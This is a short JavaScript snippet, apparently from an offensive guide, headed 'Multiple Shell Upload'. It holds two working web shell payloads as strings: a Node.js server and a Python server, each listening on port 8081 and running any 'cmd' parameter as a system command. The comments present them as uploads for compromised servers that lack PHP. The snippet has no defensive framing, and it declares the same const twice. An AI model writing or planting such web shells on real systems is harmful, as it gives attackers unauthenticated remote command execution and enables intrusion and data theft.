// For Node.js server
//Technique 1: Multiple Shell Upload (Python/Node.js)
//If the server doesn't support PHP, modify the payload:
const shellContent = `
const http = require('http');
const { exec } = require('child_process');

http.createServer((req, res) => {
    const url = new URL(req.url, 'http://localhost');
    const cmd = url.searchParams.get('cmd');
    if (cmd) {
        exec(cmd, (error, stdout) => {
            res.end(stdout || error);
        });
    } else {
        res.end('Shell running');
    }
}).listen(8081);
`;

// For Python server
const shellContent = `
#!/usr/bin/env python3
import os
import cgi
from http.server import HTTPServer, BaseHTTPRequestHandler

class ShellHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        cmd = self.path.split('cmd=')[-1] if 'cmd=' in self.path else ''
        if cmd:
            output = os.popen(cmd).read()
            self.send_response(200)
            self.end_headers()
            self.wfile.write(output.encode())

HTTPServer(('0.0.0.0', 8081), ShellHandler).serve_forever()
`;
